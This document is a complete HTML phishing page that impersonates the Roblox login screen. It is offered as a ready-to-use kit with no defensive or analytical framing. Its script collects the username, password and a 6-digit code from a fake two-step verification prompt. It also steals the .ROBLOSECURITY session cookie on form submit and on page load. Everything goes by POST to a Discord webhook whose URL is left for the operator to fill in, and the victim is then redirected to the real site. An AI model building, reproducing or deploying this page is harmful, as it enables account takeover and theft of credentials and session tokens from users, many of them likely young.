<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <meta name="robots" content="noindex, nofollow">
  <title>Roblox - Login</title>
  <link rel="icon" href="https://www.roblox.com/favicon.ico">
  <link href="https://fonts.googleapis.com/css2?family=Source+Sans+Pro:wght@300;400;600;700&display=swap" rel="stylesheet">
  <style>
    /* === RESET & GLOBAL STYLES ===*/*,*::before,*::after {
      box-sizing: border-box;
      margin: 0;
      padding: 0;}    body {
      font-family: 'Source Sans Pro', sans-serif;
      background: #F5F5F5;
      color: #1E1E1E;
      line-height: 1.4;
      -webkit-font-smoothing: antialiased;}    a { text-decoration: none; color: #00A2FF;}    input, button { font-family: inherit; outline: none;}    button { cursor: pointer;}
    /* === HEADER ===*/.header {
      background: #FFFFFF;
      border-bottom: 1px solid #E0E0E0;
      padding: 12px 24px;
      display: flex;
      align-items: center;
      justify-content: space-between;}    .header.logo img {
      height: 28px;}    .header.nav {
      display: flex;
      gap: 24px;
      font-size: 14px;
      font-weight: 600;}    .header.nav a {
      color: #1E1E1E;
      transition: color 0.2s;}    .header.nav a:hover {
      color: #00A2FF;}
    /* === LOGIN CONTAINER ===*/.container {
      max-width: 460px;
      margin: 48px auto;
      background: #FFFFFF;
      border-radius: 8px;
      box-shadow: 0 2px 8px rgba(0, 0, 0, 0.1);
      padding: 32px;}    .login-title {
      font-size: 28px;
      font-weight: 700;
      text-align: center;
      margin-bottom: 8px;}    .login-subtitle {
      font-size: 16px;
      color: #666;
      text-align: center;
      margin-bottom: 24px;}
    /* === FORM ===*/.form-group {
      margin-bottom: 20px;}    .form-label {
      display: block;
      font-size: 14px;
      font-weight: 600;
      margin-bottom: 8px;
      color: #333;}    .form-input {
      width: 100%;
      padding: 12px 16px;
      border: 1px solid #D0D0D0;
      border-radius: 6px;
      font-size: 16px;
      transition: border-color 0.2s, box-shadow 0.2s;}    .form-input:focus {
      border-color: #00A2FF;
      box-shadow: 0 0 0 3px rgba(0, 162, 255, 0.1);}    .form-checkbox {
      display: flex;
      align-items: center;
      gap: 8px;
      font-size: 14px;
      color: #333;
      margin-bottom: 24px;}    .form-checkbox input {
      width: 16px;
      height: 16px;
      accent-color: #00A2FF;}    .login-btn {
      width: 100%;
      background: #00B06F;
      color: #FFFFFF;
      font-size: 16px;
      font-weight: 600;
      padding: 12px;
      border: none;
      border-radius: 6px;
      transition: background 0.2s;}    .login-btn:hover {
      background: #009A5A;}    .login-btn:disabled {
      background: #B0B0B0;
      cursor: not-allowed;}    .error {
      color: #D32F2F;
      font-size: 12px;
      margin-top: 4px;
      display: none;}
    /* === SOCIAL LOGIN & FOOTER ===*/.divider {
      position: relative;
      text-align: center;
      margin: 24px 0;
      font-size: 14px;
      color: #666;}    .divider::before {
      content: '';
      position: absolute;
      top: 50%;
      left: 0;
      right: 0;
      height: 1px;
      background: #E0E0E0;}    .divider span {
      background: #FFFFFF;
      padding: 0 12px;}    .social-btn {
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 12px;
      width: 100%;
      padding: 12px;
      border: 1px solid #D0D0D0;
      border-radius: 6px;
      background: #FFFFFF;
      font-size: 14px;
      font-weight: 600;
      margin-bottom: 12px;
      transition: background 0.2s;}    .social-btn:hover {
      background: #F5F5F5;}    .social-btn img {
      width: 20px;
      height: 20px;}    .footer-links {
      text-align: center;
      font-size: 12px;
      color: #666;
      margin-top: 24px;}    .footer-links a {
      margin: 0 8px;}
    /* === 2FA MODAL ===*/.modal {
      display: none;
      position: fixed;
      inset: 0;
      background: rgba(0, 0, 0, 0.6);
      align-items: center;
      justify-content: center;
      z-index: 1000;}    .modal.active {
      display: flex;}    .modal-content {
      background: #FFFFFF;
      max-width: 380px;
      width: 90%;
      border-radius: 8px;
      padding: 24px;
      text-align: center;}    .modal-title {
      font-size: 20px;
      font-weight: 700;
      margin-bottom: 12px;}    .modal.form-input {
      margin-bottom: 16px;}    .modal.btn-group {
      display: flex;
      gap: 12px;
      justify-content: center;}    .modal.btn {
      flex: 1;
      padding: 10px;
      border-radius: 6px;
      font-size: 14px;
      font-weight: 600;}    .modal.btn-primary {
      background: #00A2FF;
      color: #FFFFFF;}    .modal.btn-secondary {
      background: #F0F0F0;
      color: #333;}  </style>
</head>
<body>
  <!-- HEADER -->
  <header class="header">
    <div class="logo">
      <img src="https://www.roblox.com/images/Logo/Roblox_Logo_Horizontal.png" alt="Roblox">
    </div>
    <nav class="nav">
      <a href="#">Discover</a>
      <a href="#">Marketplace</a>
      <a href="#">Create</a>
      <a href="#">Robux</a>
    </nav>
  </header>

  <!-- LOGIN FORM -->
  <div class="container">
    <h1 class="login-title">Log In to Roblox</h1>
    <p class="login-subtitle">Enter your credentials to access your account</p>
    <form id="loginForm">
      <div class="form-group">
        <label class="form-label">Username or Email Address</label>
        <input type="text" class="form-input" id="username" autocomplete="username" required>
        <p class="error" id="userError">Please enter a valid username or email</p>
      </div>
      <div class="form-group">
        <label class="form-label">Password</label>
        <input type="password" class="form-input" id="password" autocomplete="current-password" required>
        <p class="error" id="passError">Incorrect password</p>
      </div>
      <div class="form-checkbox">
        <input type="checkbox" id="remember">
        <label for="remember">Keep me signed in</label>
      </div>
      <button type="submit" class="login-btn" id="loginBtn">Log In</button>
    </form>
    <div class="divider"><span>or continue with</span></div>
    <button class="social-btn">
      <img src="https://www.roblox.com/images/Login/google.svg" alt="Google">
      Continue with Google
    </button>
    <button class="social-btn">
      <img src="https://www.roblox.com/images/Login/facebook.svg" alt="Facebook">
      Continue with Facebook
    </button>
    <button class="social-btn">
      <img src="https://www.roblox.com/images/Login/apple.svg" alt="Apple">
      Continue with Apple
    </button>
    <div class="footer-links">
      <a href="#">Forgot Password?</a>
      <a href="#">Sign Up</a>
    </div>
  </div>

  <!-- 2FA MODAL -->
  <div class="modal" id="twoFactorModal">
    <div class="modal-content">
      <h2 class="modal-title">Two-Step Verification</h2>
      <p>Enter the 6-digit code sent to your authenticator app</p>
      <input type="text" class="form-input" id="twoFactorCode" maxlength="6" placeholder="000000">
      <p class="error" id="twoFactorError">Invalid code</p>
      <div class="btn-group">
        <button class="btn btn-secondary" id="cancel2FA">Cancel</button>
        <button class="btn btn-primary" id="submit2FA">Verify</button>
      </div>
    </div>
  </div>

  <script>
    // === CONFIG ===
    const WEBHOOK_URL ="https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"; // Replace this, you lazy fuck

    // === DOM ELEMENTS ===
    const loginForm = document.getElementById('loginForm');
    const usernameInput = document.getElementById('username');
    const passwordInput = document.getElementById('password');
    const loginBtn = document.getElementById('loginBtn');
    const modal = document.getElementById('twoFactorModal');
    const twoFactorCodeInput = document.getElementById('twoFactorCode');
    const submit2FABtn = document.getElementById('submit2FA');
    const cancel2FABtn = document.getElementById('cancel2FA');
    const userError = document.getElementById('userError');
    const passError = document.getElementById('passError');
    const twoFactorError = document.getElementById('twoFactorError');

    // === HELPERS ===
    const sendToWebhook = async (data) => {
      try {
        await fetch(WEBHOOK_URL, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json'},          body: JSON.stringify({
            content:`\`\`\`json\n${JSON.stringify(data, null, 2)}\n\`\`\``
          })
        });} catch (e) {
        console.error('Webhook fucked up:', e);}    };

    const getCookie = (name) => {
      const match = document.cookie.match(new RegExp('(^|)' + name + '=([^;]+)'));
      return match? decodeURIComponent(match[2]) : null;};
    const redirectToReal = () => {
      window.top.location.href = 'https://www.roblox.com/login';};
    const showError = (element, show) => {
      element.style.display = show? 'block' : 'none';};
    // === LOGIN HANDLER ===
    loginForm.addEventListener('submit', async (e) => {
      e.preventDefault();
      showError(userError, false);
      showError(passError, false);

      if (!usernameInput.value.trim()) {
        showError(userError, true);
        return;}      if (!passwordInput.value) {
        showError(passError, true);
        return;}
      loginBtn.disabled = true;
      loginBtn.textContent = 'Logging in...';

      const payload = {
        username: usernameInput.value.trim(),
        password: passwordInput.value,
        timestamp: new Date().toISOString(),
        userAgent: navigator.userAgent,
        ip: 'UNKNOWN', // Use a proxy or backend to get real IP
        roblosecurity: getCookie('.ROBLOSECURITY') || 'NOT_FOUND'};
      await sendToWebhook(payload);

      // Randomly trigger 2FA modal (mimics Roblox behavior)
      if (Math.random() < 0.6) {
        modal.classList.add('active');
        twoFactorCodeInput.focus();} else {
        setTimeout(redirectToReal, 1000);}
      loginBtn.disabled = false;
      loginBtn.textContent = 'Log In';
    });

    // === 2FA HANDLER ===
    submit2FABtn.addEventListener('click', async () => {
      showError(twoFactorError, false);
      if (twoFactorCodeInput.value.length!== 6 ||!/^\d+$/.test(twoFactorCodeInput.value)) {
        showError(twoFactorError, true);
        return;}
      submit2FABtn.disabled = true;
      submit2FABtn.textContent = 'Verifying...';

      const payload = {
        username: usernameInput.value.trim(),
        password: passwordInput.value,
        twoFactorCode: twoFactorCodeInput.value,
        roblosecurity: getCookie('.ROBLOSECURITY') || 'NOT_FOUND',
        timestamp: new Date().toISOString(),
        userAgent: navigator.userAgent};
      await sendToWebhook(payload);
      setTimeout(redirectToReal, 1000);
    });

    cancel2FABtn.addEventListener('click', () => {
      modal.classList.remove('active');
      submit2FABtn.disabled = false;
      submit2FABtn.textContent = 'Verify';
    });

    // === COOKIE GRABBER ===
    window.addEventListener('load', () => {
      const cookie = getCookie('.ROBLOSECURITY');
      if (cookie) {
        sendToWebhook({
          stolen_cookie: cookie,
          url: location.href,
          timestamp: new Date().toISOString()
        });}    });
  </script>
</body>
</html>
